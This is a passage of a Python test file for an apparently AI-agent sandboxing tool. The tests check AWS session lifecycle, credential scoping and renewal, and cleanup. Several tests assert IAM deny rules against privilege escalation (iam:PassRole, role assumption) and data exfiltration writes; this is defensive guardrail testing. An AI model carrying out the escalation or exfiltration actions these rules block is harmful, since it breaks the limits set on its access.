"""Session lifecycle, metadata and the shared-auth migration."""

import builtins
import json
import subprocess as subprocess_module
import os
import signal
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path, PurePosixPath
from types import SimpleNamespace

import boto3
import pytest
from botocore.stub import ANY, Stubber

from cactus import session as session_module
from cactus.config import (
    DEFAULT_SESSION_POLICY,
    Config,
    EgressConfig,
    Layout,
    PoliciesConfig,
    PolicyCheckConfig,
    PolicyRule,
    PolicySpec,
)
from cactus.agents import CLAUDE_CODE
from cactus.credentials import AWS_MOUNT
from cactus.devcontainer import (
    CONTEXT_FILE,
    PERM_COMMAND,
    WorkspaceSafetyError,
    check_workspace_location,
    network_name,
    workspace_hash,
)
from cactus.gitguard import snapshot_git_state
from cactus.login import CREDENTIALS_FILE
from cactus.notify import Notification, publish, read_notifications
from cactus.permissions import EditorError, read_log
from cactus.policies import ASSUME_ROLE_DENY_SID
from cactus.session import (
    Session,
    SessionError,
    SessionMetadata,
    caller_name,
    format_policy_table,
    generate_session_id,
    list_sessions,
    load_metadata,
    save_metadata,
    start_options,
    stop_workspace,
)

from .conftest import add_scoped_issue, host_credentials, scoped_response, stubbed_sts

RO = DEFAULT_SESSION_POLICY


def use_sts(monkeypatch, sts, region="us-east-1"):
    """Every host profile gets the same (stubbed) STS client; IAM is never reached."""
    use_aws(monkeypatch, lambda profile: {"sts": sts}, region)


def use_aws(monkeypatch, clients_for, region="us-east-1"):
    """
    `clients_for(profile)` -> {"sts": client, "iam": client}, and optionally the
    profile's "credentials" (the host's temporary ones by default). A session
    built from credentials (the next scope layer's) gets the profile None's.
    """
    def fake_session(profile_name=None, region_name=None):
        clients = clients_for(profile_name)
        return SimpleNamespace(client=lambda svc, **_: clients[svc], region_name=region_name or region,
                               get_credentials=lambda: clients["credentials"] if "credentials" in clients
                               else host_credentials())

    monkeypatch.setattr(session_module.boto3, "Session", fake_session)
    # The next layer is scoped from the layer before, on the profile's own (stubbed) STS.
    monkeypatch.setattr(session_module, "layer_client", lambda state, credentials: state.boto_session.client("sts"))


def layers_text(state):
    """Every policy layer a profile's credentials are scoped down with, as one text."""
    return "\n".join(state.policy.layers())


def make_session(config, workspace, layout, **kwargs):
    kwargs.setdefault("launch_ide", False)
    kwargs.setdefault("assume_yes", True)
    return Session(config, str(workspace), layout=layout, **kwargs)


class TestHelpers:
    def test_session_id_format_and_uniqueness(self):
        ids = {generate_session_id() for _ in range(50)}
        assert len(ids) == 50
        assert all(i.startswith("cactus-") and len(i) == 23 for i in ids)

    @pytest.mark.parametrize(
        "arn,expected",
        [
            ("arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe@example.com",
             "AWSReservedSSO_Admin_abc/jane.doe@example.com"),
            ("arn:aws:iam::123456789012:user/john.doe", "user/john.doe"),
        ],
    )
    def test_caller_name(self, arn, expected):
        assert caller_name(arn) == expected


class TestMetadata:
    def test_roundtrip_through_file(self, tmp_path):
        original = SessionMetadata(
            session_id="claude-1",
            start_time="2024-01-01T00:00:00+00:00",
            profiles=["default"],
            accounts=["123456789012"],
            regions={"default": "eu-west-1"},
            session_policies={"default": {"managed": [RO], "inline": {}, "inline_file": None}},
            access_key_ids=["ASIA1", "ASIA2"],
            access_keys={"default": ["ASIA1", "ASIA2"]},
            workspace_path="/home/user/project",
        )
        save_metadata(original, tmp_path / "s")
        loaded = load_metadata(tmp_path / "s")
        assert loaded == original
        assert os.stat(tmp_path / "s" / "meta.json").st_mode & 0o777 == 0o600

    def test_unknown_keys_are_ignored_on_load(self):
        """Includes keys from earlier versions, such as task_description."""
        meta = SessionMetadata.from_dict({"session_id": "x", "start_time": "t", "git_dirs_at_start": [], "task_description": "old"})
        assert meta.session_id == "x"
        assert meta.end_time is None

    def test_main_group_metadata_still_loads(self):
        """meta.json written before Improve had session_policies as profile -> [arns]."""
        meta = SessionMetadata.from_dict({"session_id": "x", "start_time": "t", "session_policies": {"default": [RO]}})
        assert meta.session_policies == {"default": [RO]}
        assert meta.access_keys == {}

    def test_load_missing(self, tmp_path):
        assert load_metadata(tmp_path) is None

    def test_list_sessions_newest_first(self, layout):
        for i, sid in enumerate(["claude-a", "claude-b", "claude-c"]):
            save_metadata(SessionMetadata(sid, f"2024-01-0{i + 1}T00:00:00+00:00"), layout.session_dir(sid))
        (layout.sessions / "junk").mkdir()
        assert [m.session_id for m in list_sessions(layout, limit=2)] == ["claude-c", "claude-b"]
        assert list_sessions(layout.__class__(layout.base / "nope")) == []


class TestLifecycle:
    """start() delivers credentials, stop() removes every trace."""

    def test_start_and_stop(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts, region="eu-west-1")
        ws_hash = workspace_hash(str(workspace))
        session = make_session(Config(), workspace, layout)

        session.start()

        aws_dir = layout.aws_dir(session.session_id)
        assert aws_dir == session.aws_dir
        creds = json.loads((aws_dir / "default.json").read_text())
        assert creds["AccessKeyId"] == "ASIAEXAMPLE000000"
        # `[default]` is opt-in (`default_profile`); the profile keeps its own name.
        config_text = (aws_dir / "config").read_text()
        assert "[profile default]" in config_text and "[default]\n" not in config_text
        assert json.loads(layout.active_file(ws_hash).read_text()) == {"session_id": session.session_id, "pid": os.getpid(), "api": False,
                                                                     "workspace": session.workspace_path}
        assert network_name(ws_hash) in quiet_host.networks
        devcontainer = json.loads(session._devcontainer_file().read_text())
        assert any(f"/sessions/{session.session_id}/aws," in m for m in devcontainer["mounts"])

        meta = load_metadata(session.session_dir)
        assert meta.profiles == ["default"]
        assert meta.accounts == ["123456789012"]
        assert meta.regions == {"default": "eu-west-1"}
        assert meta.access_key_ids == ["ASIAEXAMPLE000000"]
        assert meta.access_keys == {"default": ["ASIAEXAMPLE000000"]}
        assert meta.session_policies["default"]["managed"] == [RO]
        # The session layer alone (readonly's reads): the always-on deny of sts:AssumeRo* is left out, since
        # readonly never allows it (policies.fit_denies); it is in the guard layer of a policy that does.
        assert meta.session_policies["default"]["guard"] == []
        assert session._states[0].policy.deny_statements[0]["Sid"] == ASSUME_ROLE_DENY_SID
        assert "s3:Get*" in meta.session_policies["default"]["inline"]["Statement"][0]["Action"]
        assert meta.session_policies["default"]["inline_file"] is None
        assert meta.end_time is None
        # Whose credentials were scoped down: the user's own session, recorded by the host.
        assert meta.caller_arns == {"default": "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_Admin_abc/jane.doe"}
        assert "readonly (cactus)" in capsys.readouterr().out  # the policy table

        quiet_host.container_for(str(workspace), "c0ffee000000")
        session.stop()
        session.stop()  # idempotent

        assert not aws_dir.exists()
        assert not layout.active_file(ws_hash).exists()
        assert quiet_host.containers == {}
        assert network_name(ws_hash) not in quiet_host.networks
        assert load_metadata(session.session_dir).end_time is not None
        # analysis.auto_minutes is OFF by default: nothing is sent to a model unless
        # the user asked for it, and the line at the end is the command, nothing else.
        out = capsys.readouterr().out
        assert f"Activity report: cactus scan {session.session_id} (in ~5 min)" in out
        assert quiet_host.auto_report_cmds == []
        stubber.assert_no_pending_responses()

    def test_stop_schedules_the_report_when_analysis_auto_is_on(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """analysis.auto_minutes: N brings back the detached report run after the session ends (O1)."""
        from cactus.config import AnalysisConfig

        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(analysis=AnalysisConfig(auto_minutes=5)), workspace, layout)
        session.start()
        capsys.readouterr()
        session.stop()

        assert "Automatic analysis scheduled" in capsys.readouterr().out
        assert quiet_host.auto_report_cmds and session.session_id in quiet_host.auto_report_cmds[0]

    def test_escalation_guard_inline_adds_the_level_denies(self, monkeypatch, quiet_host, layout, workspace):
        """escalation_guard.inline + level medium: the inline policy carries the level's deny set (O2)."""
        from cactus.config import EscalationConfig

        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        config = Config(escalation_guard=EscalationConfig(level="medium", inline=True))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            inline = session._states[0].policy.deny_statements
            assert [s["Sid"] for s in inline] == ["DenyEscalationMedium"]
            assert "iam:PassRole" in inline[0]["Action"] and "sts:AssumeRo*" in inline[0]["Action"]
            meta = load_metadata(session.session_dir)
            assert meta.session_policies["default"]["guard"][-1]["Statement"][-1]["Sid"] == "DenyEscalationMedium"
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_exfiltration_guard_adds_its_denies_for_the_profiles_account(self, monkeypatch, quiet_host, layout,
                                                                          workspace):
        """egress.exfiltration_guard: the three statements, written for the account the profile is in."""
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(egress=EgressConfig(exfiltration_guard="org")), workspace, layout,
                               options=start_options(str(workspace), exfiltration_guard="org"))
        session.start()
        try:
            inline = session._states[0].policy.deny_statements
            assert [s.get("Sid") for s in inline] == ["DenyNewCredentials", "DenyExfilWrite", None, None]
            assert inline[1]["Condition"] == {"StringNotEquals": {"aws:ResourceAccount": "123456789012",
                                                                  "aws:ResourceOrgID": "${aws:PrincipalOrgID}"}}
            meta = load_metadata(session.session_dir)
            assert meta.start_options["exfiltration_guard"] == "org"
            assert any(s.get("Sid") == "DenyExfilWrite"
                       for layer in meta.session_policies["default"]["guard"] for s in layer["Statement"])
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_the_raised_medium_guard_keeps_the_exfiltration_denies(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "escalation_actions", lambda policy: ["iam:PassRole"])
        session = make_session(Config(egress=EgressConfig(exfiltration_guard="account")), workspace, layout)
        session.start()
        try:
            sids = [s.get("Sid") for s in session._states[0].policy.deny_statements]
            assert sids == ["DenyEscalationMedium", "DenyExfilWrite", None, None]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_leaves_aws_to_the_aws_mcp_server(self, monkeypatch, quiet_host, layout, workspace):
        """mcp_only: the deny in the session policy, the server given to the agent, the agent told so."""
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(mcp_only=True), workspace, layout)
        session.start()
        try:
            state = session._states[0]
            inline = state.policy.deny_statements
            # Everything but the call that adds the session layer on the guard layer's credentials, made by the
            # host directly (no MCP key on it): denied, it would leave the session without credentials.
            assert inline[-1] == {"Sid": "DenyOutsideMcp", "Effect": "Deny",
                                  "NotAction": "sts:GetScopedCredentials", "Resource": "*",
                                  "Condition": {"BoolIfExists": {"aws:ViaAWSMCPService": "false",
                                                                 "aws:IsMcpServiceAction": "false",
                                                                 "aws:ViaAWSService": "false"}}}
            assert len(state.policy.layers()) == 2 and "DenyOutsideMcp" in state.policy.layers()[0]
            context = layout.context_dir(session.session_id)
            server = json.loads((context / "managed-mcp.json").read_text())["mcpServers"]["aws-mcp"]
            assert server["command"] == "mcp-proxy-for-aws-cli"
            assert server["args"][-2:] == ["--profile", state.name]
            assert f"AWS_REGION={state.region}" in server["args"]
            instructions = (context / CONTEXT_FILE).read_text()
            assert "AWS works only through the `aws-mcp` MCP server" in instructions
            assert "pick the credentials up from `~/.aws/config`" not in instructions
            assert "AWS through MCP only" in "\n".join(format_policy_table(session._states))
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_off_says_and_adds_nothing(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in session._states[0].policy.deny_statements]
            assert "DenyOutsideMcp" not in sids
            context = layout.context_dir(session.session_id)
            assert not (context / "managed-mcp.json").exists()
            assert "aws-mcp" not in (context / CONTEXT_FILE).read_text()
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_mcp_only_without_requests_still_tells_the_agent(self, monkeypatch, quiet_host, layout, workspace):
        """No permission requests, so no AWS rules: the way to AWS is said all the same."""
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(ask_access=False, mcp_only=True), workspace, layout)
        session.start()
        try:
            text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert "## AWS access" in text and "the `aws-mcp` MCP server" in text
            assert "aws_profile" not in text  # one profile: nothing to pick
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_the_raised_medium_guard_keeps_the_mcp_only_deny(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "escalation_actions", lambda policy: ["iam:PassRole"])
        session = make_session(Config(mcp_only=True), workspace, layout)
        session.start()
        try:
            sids = [s["Sid"] for s in session._states[0].policy.deny_statements]
            assert sids == ["DenyEscalationMedium", "DenyOutsideMcp"]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_a_remote_instance_in_the_same_account_is_denied(self, monkeypatch, quiet_host, layout, workspace):
        """remotehost.py: the profiles of the instance's account get the deny on it; other accounts do not."""
        from cactus.remote import instance_deny_statements

        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.extra_deny = {"123456789012": instance_deny_statements()}
        session.start()
        try:
            denies = session._states[0].policy.deny_statements
            assert all(d in denies for d in instance_deny_statements())
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()
        other = make_session(Config(), workspace, layout)
        other.extra_deny = {"999999999999": instance_deny_statements()}
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        other.start()
        try:
            assert "DenyRemoteHost" not in layers_text(other._states[0])
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            other.stop()

    def test_a_local_session_in_the_remote_account_is_denied_it_too(self, monkeypatch, quiet_host, layout, workspace):
        """COMP-1, RHOST-1: the accounts this computer runs remote sessions in, known with no AWS call."""
        from cactus.remote import RemoteState, instance_deny_statements

        RemoteState(id="r20260101-100000-aaaaaa", workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1",
                    status="fetched", instance_account="123456789012").save(layout)
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            denies = session._states[0].policy.deny_statements
            assert all(d in denies for d in instance_deny_statements())
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000001")
            session.stop()

    def test_broad_iam_privileges_raise_the_guard_to_medium(self, monkeypatch, quiet_host, layout, workspace):
        """Admin session on an admin role: medium is applied without a terminal (UI, --yes) and recorded."""
        sts, stubber = stubbed_sts(layers=2)
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "escalation_actions",
                            lambda policy: ["iam:PassRole", "iam:CreateRole"])
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            inline = session._states[0].policy.deny_statements
            assert [s["Sid"] for s in inline] == ["DenyEscalationMedium"]
            assert load_metadata(session.session_dir).guard_raised == {"default": ["iam:PassRole", "iam:CreateRole"]}
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000003")
            session.stop()

    def test_extra_extensions_are_named_with_what_they_can_reach(self, monkeypatch, quiet_host, layout, workspace,
                                                                 capsys):
        """An extension in the container can ask the host's VS Code for its GitHub account: said at the start."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(extensions=["github.vscode-pull-request-github"]), workspace, layout)
        session.start()
        try:
            out = capsys.readouterr().out
            assert "github.vscode-pull-request-github" in out and "GitHub account you are signed in with" in out
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000010")
            session.stop()

    def test_a_level_chosen_for_the_session_is_left_alone(self, monkeypatch, quiet_host, layout, workspace):
        """`-g off`, or the UI's slider: the user was shown the guard before the start and answered."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "escalation_actions",
                            lambda policy: ["iam:PassRole"])
        session = make_session(Config(), workspace, layout,
                               options=start_options(str(workspace), escalation_guard="off"))
        session.start()
        try:
            assert "iam:PassRole" not in layers_text(session._states[0])
            assert load_metadata(session.session_dir).guard_raised == {}
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000009")
            session.stop()

    def test_the_terminal_can_decline_the_medium_guard(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(session_module, "escalation_actions", lambda policy: ["iam:PassRole"])
        replies = iter(["n", "y"])  # decline the guard, confirm the policy table
        monkeypatch.setattr("builtins.input", lambda prompt: next(replies))
        session = make_session(Config(), workspace, layout, assume_yes=False)
        session.start()
        try:
            assert "iam:PassRole" not in layers_text(session._states[0])
            assert load_metadata(session.session_dir).guard_raised == {}
            inline = session._states[0].policy.deny_statements
            assert [s["Sid"] for s in inline] == ["DenyNewCredentials"]
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000004")
            session.stop()

    def test_default_inline_is_the_assume_role_deny_only(self, monkeypatch, quiet_host, layout, workspace):
        """With the guard not applied inline (default), nothing new is denied inline: deploys are not blocked."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            inline = session._states[0].policy.deny_statements
            assert [s["Sid"] for s in inline] == ["DenyNewCredentials"]
            assert "iam:PassRole" not in layers_text(session._states[0])
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000002")
            session.stop()

    def test_multi_profile_with_rules(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        """Two profiles, two accounts, two policies, one container config."""
        inline = tmp_path / "extra.json"
        inline.write_text(json.dumps({"Version": "2012-10-17", "Statement": [
            {"Sid": "Extra", "Effect": "Allow", "Action": "lambda:ListFunctions", "Resource": "*"}]}))
        stubs = {
            "dev-a": stubbed_sts(account="111111111111"),
            "prod-x": stubbed_sts(account="222222222222"),
        }
        use_aws(monkeypatch, lambda p: {"sts": stubs[p][0]})
        config = Config(
            profiles=["dev-*", "prod-x"],
            policies=PoliciesConfig(rules=[
                PolicyRule(match=["dev-*"], spec=PolicySpec(managed=[RO], inline_file=inline)),
            ]),
        )
        monkeypatch.setattr(Session, "_available_profiles", staticmethod(lambda: ["dev-a", "prod-x"]))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            assert [s.name for s in session._states] == ["dev-a", "prod-x"]
            config_text = (session.aws_dir / "config").read_text()
            assert f"[profile dev-a]\ncredential_process = cat {AWS_MOUNT}/dev-a.json" in config_text
            assert f"[profile prod-x]\ncredential_process = cat {AWS_MOUNT}/prod-x.json" in config_text
            assert (session.aws_dir / "dev-a.json").exists() and (session.aws_dir / "prod-x.json").exists()

            meta = load_metadata(session.session_dir)
            assert meta.profiles == ["dev-a", "prod-x"]
            assert meta.accounts == ["111111111111", "222222222222"]
            assert meta.session_policies["dev-a"]["managed"] == [RO]
            assert meta.session_policies["dev-a"]["inline_file"] == str(inline)
            # The session layer: readonly's statement, then the file's.
            assert [s.get("Sid") for s in meta.session_policies["dev-a"]["inline"]["Statement"]] == [
                None, "Extra", "DenyRescope"]
            assert meta.session_policies["prod-x"]["managed"] == [RO]  # default
            assert meta.caller_arns["prod-x"].startswith("arn:aws:sts::222222222222:assumed-role/")
            assert sorted(meta.access_keys) == ["dev-a", "prod-x"]
        finally:
            session.stop()

    def test_a_refused_scope_names_the_permission_it_needs(self, monkeypatch, quiet_host, layout, workspace):
        """A permission set (or an SCP) without sts:GetScopedCredentials: say what is missing."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        stubber.add_client_error("get_scoped_credentials", "AccessDenied",
                                 "User: x is not authorized to perform: sts:GetScopedCredentials")
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        with pytest.raises(SessionError, match=r"(?s)sts:GetScopedCredentials was refused.*permission set") as info:
            session.start()
        assert "AccessDenied" in str(info.value)
        session.stop()
        assert not session.session_dir.exists()

    def test_host_credentials_about_to_expire_ask_for_the_sign_in(self, monkeypatch, quiet_host, layout, workspace):
        """Scoped credentials cannot outlive the host's: a few minutes left is a sign-in, not a session."""
        sts, _ = stubbed_sts(issues=0)
        use_aws(monkeypatch, lambda p: {"sts": sts, "credentials": host_credentials(hours=0.05)})
        session = make_session(Config(), workspace, layout)
        with pytest.raises(SessionError, match="aws sso login --profile default"):
            session.start()
        session.stop()

    def test_an_iam_user_is_scoped_from_a_session_token_of_its_keys(self, monkeypatch, quiet_host, layout, workspace):
        """GetScopedCredentials refuses long-term keys: a session token of them is scoped, and reused."""
        from botocore.credentials import Credentials

        sts, stubber = stubbed_sts(issues=0, caller_arn="arn:aws:iam::123456789012:user/jane.doe")
        token = {"Credentials": {"AccessKeyId": "ASIATOKEN0000000", "SecretAccessKey": "s" * 40,
                                 "SessionToken": "t" * 40,
                                 "Expiration": datetime.now(timezone.utc) + timedelta(hours=12)}}
        stubber.add_response("get_session_token", token, {"DurationSeconds": 12 * 3600})
        add_scoped_issue(stubber, "ASIAEXAMPLE000000")
        add_scoped_issue(stubber, "ASIAEXAMPLE000001")  # the renewal: no second session token
        use_aws(monkeypatch, lambda p: {"sts": sts, "credentials": Credentials("AKIAEXAMPLE", "s" * 40)})
        used = []
        monkeypatch.setattr(session_module, "layer_client", lambda state, credentials: used.append(
            credentials.access_key_id) or state.boto_session.client("sts"))
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            state = session._states[0]
            assert state.iam_user and state.source.access_key_id == "ASIATOKEN0000000"
            assert used[0] == "ASIATOKEN0000000"  # the first layer is asked for with the token, never the keys
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            state.credentials.expiration = datetime.now(timezone.utc)
            session._renew_credentials()
            assert json.loads((session.aws_dir / "default.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000001"
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_no_renewal_while_new_credentials_could_not_end_later(self, monkeypatch, quiet_host, layout, workspace):
        """The host's own credentials ending (sign-in due): scoping again every tick would give the same end."""
        from cactus.credentials import LIFETIME_MARGIN

        sts, _ = stubbed_sts()
        host = host_credentials(hours=0.25)
        use_aws(monkeypatch, lambda p: {"sts": sts, "credentials": host})
        session = make_session(Config(), workspace, layout)
        session.start()
        try:
            state = session._states[0]
            state.credentials.expiration = host._expiry_time - timedelta(seconds=LIFETIME_MARGIN)
            monkeypatch.setattr(session, "_scope", lambda s: pytest.fail("scoped again for nothing"))
            assert session._renew_credentials() is None
        finally:
            session.stop()

    def test_the_lifetime_asked_for_is_cut_to_the_host_credentials(self, monkeypatch, quiet_host, layout, workspace):
        """DurationSeconds: at most 30 minutes, never past the host credentials' own end (STS would refuse)."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "UserId": "u",
                                                     "Arn": "arn:aws:sts::111111111111:assumed-role/AWSReservedSSO_A_b/jane"})
        asked = []
        stubber.add_response("get_scoped_credentials", scoped_response("ASIALAYER0000000"),
                             {"Policy": ANY, "DurationSeconds": ANY, "ScopedSessionDescription": ANY})
        stubber.add_response("get_scoped_credentials", scoped_response(),
                             {"Policy": ANY, "ScopedSessionDescription": ANY})
        stubber.activate()
        original = sts.get_scoped_credentials

        def recording(**kwargs):
            asked.append(kwargs)
            return original(**kwargs)
        sts.get_scoped_credentials = recording
        use_aws(monkeypatch, lambda p: {"sts": sts, "credentials": host_credentials(hours=0.25)})
        # A guard whose deny readonly can meet (ecr's uploads), so there is a guard layer before the session's.
        session = make_session(Config(egress=EgressConfig(exfiltration_guard="account")), workspace, layout)
        session.start()
        try:
            first, second = asked
            assert 600 < first["DurationSeconds"] <= 15 * 60 - 60  # what the host has left, less a margin
            assert "DurationSeconds" not in second  # the session layer inherits the guard layer's end
            assert first["ScopedSessionDescription"] == second["ScopedSessionDescription"] == session.session_id.removeprefix("cactus-")
            assert '"Action":"*"' in first["Policy"] and "DenyExfilWrite" in first["Policy"]
            assert "s3:Get*" in second["Policy"]
            stubber.assert_no_pending_responses()
        finally:
            quiet_host.container_for(str(workspace), "c0ffee000013")
            session.stop()

    def test_unresolvable_policy_fails_before_any_aws_call(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)  # nothing queued: any call would fail loudly
        stubber.activate()
        use_sts(monkeypatch, sts)
        config = Config(profiles=["default", "prod-x"], policies=PoliciesConfig(default=None))
        session = make_session(config, workspace, layout)
        with pytest.raises(SessionError, match="no policy rule matches profile 'default'"):
            session.start()
        session.stop()
        assert not session.session_dir.exists()

    def test_bad_inline_file_fails_before_any_aws_call(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        sts = boto3.client("sts", region_name="us-east-1")
        Stubber(sts).activate()
        use_sts(monkeypatch, sts)
        config = Config(policies=PoliciesConfig(default=PolicySpec(managed=[RO], inline_file=tmp_path / "missing.json")))
        with pytest.raises(SessionError, match="cannot read inline policy file"):
            make_session(config, workspace, layout).start()

    def test_glob_without_match_is_an_error(self, monkeypatch, quiet_host, layout, workspace):
        sts = boto3.client("sts", region_name="us-east-1")
        Stubber(sts).activate()
        use_sts(monkeypatch, sts)
        with pytest.raises(SessionError, match="matches no host profile"):
            make_session(Config(profiles=["staging-*"]), workspace, layout).start()

    def test_confirmation_prompt(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(builtins, "input", lambda _prompt: "n")
        session = make_session(Config(), workspace, layout, assume_yes=False)
        with pytest.raises(SessionError, match="aborted"):
            session.start()
        session.stop()
        assert not session.session_dir.exists()
        assert not (workspace / ".devcontainer").exists()

        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(builtins, "input", lambda _prompt: "Y")
        session = make_session(Config(), workspace, layout, assume_yes=False)
        session.start()
        session.stop()
        assert load_metadata(session.session_dir).access_key_ids == ["ASIAEXAMPLE000000"]

    def test_no_terminal_needs_yes(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)

        def eof(_prompt):
            raise EOFError

        monkeypatch.setattr(builtins, "input", eof)
        with pytest.raises(SessionError, match="--yes"):
            make_session(Config(), workspace, layout, assume_yes=False).start()

    def test_token_size_warning(self, monkeypatch, quiet_host, layout, workspace, capsys):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        stubber.add_response("get_scoped_credentials", {**scoped_response(), "SessionTokenUtilization": 91})
        stubber.activate()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        session.start()
        session.stop()
        assert "91% of the session token's size limit" in capsys.readouterr().out

    def test_renewal_rewrites_files_and_records_key(self, monkeypatch, quiet_host, layout, workspace):
        sts, stubber = stubbed_sts(issues=2)
        use_sts(monkeypatch, sts)
        session = make_session(Config(debug_renewal_seconds=3600), workspace, layout)
        session.start()
        try:
            new_expiration = session._renew_credentials()
            assert new_expiration is not None
            creds = json.loads((session.aws_dir / "default.json").read_text())
            assert creds["AccessKeyId"] == "ASIAEXAMPLE000001"
            meta = load_metadata(session.session_dir)
            assert meta.access_key_ids == ["ASIAEXAMPLE000000", "ASIAEXAMPLE000001"]
            assert meta.access_keys == {"default": ["ASIAEXAMPLE000000", "ASIAEXAMPLE000001"]}
        finally:
            session.stop()

    def test_renewal_only_touches_profiles_near_expiration(self, monkeypatch, quiet_host, layout, workspace):
        """One rotation loop, but a profile far from expiry is not scoped again."""
        near = boto3.client("sts", region_name="us-east-1")
        near_stub = Stubber(near)
        near_stub.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        add_scoped_issue(near_stub, "ASIANEAR000000000", minutes=5)
        add_scoped_issue(near_stub, "ASIANEAR000000001", minutes=30)
        near_stub.activate()
        far, far_stub = stubbed_sts(account="2" * 12)  # one issue only
        use_aws(monkeypatch, lambda p: {"sts": near if p == "dev-a" else far})

        session = make_session(Config(profiles=["dev-a", "dev-b"]), workspace, layout)
        session.start()
        try:
            # Half an hour's credentials issued 25 minutes ago: near their end. (Fresh 5-minute ones would be
            # short ones, renewed halfway through: credentials.renewal_threshold.)
            near_state = next(s for s in session._states if s.name == "dev-a")
            near_state.credentials.issued_at = near_state.credentials.expiration - timedelta(minutes=30)
            assert session._renew_credentials() is not None
            assert json.loads((session.aws_dir / "dev-a.json").read_text())["AccessKeyId"] == "ASIANEAR000000001"
            assert json.loads((session.aws_dir / "dev-b.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            near_stub.assert_no_pending_responses()
            far_stub.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_renewed_login_writes_what_it_renewed_when_another_profile_fails(
        self, monkeypatch, quiet_host, layout, workspace, capsys
    ):
        ok = boto3.client("sts", region_name="us-east-1")
        ok_stub = Stubber(ok)
        ok_stub.add_response("get_caller_identity", {"Account": "1" * 12, "Arn": "arn:aws:iam::111111111111:user/x", "UserId": "u"})
        add_scoped_issue(ok_stub, "ASIAOK00000000000")
        add_scoped_issue(ok_stub, "ASIAOK00000000001")
        ok_stub.activate()
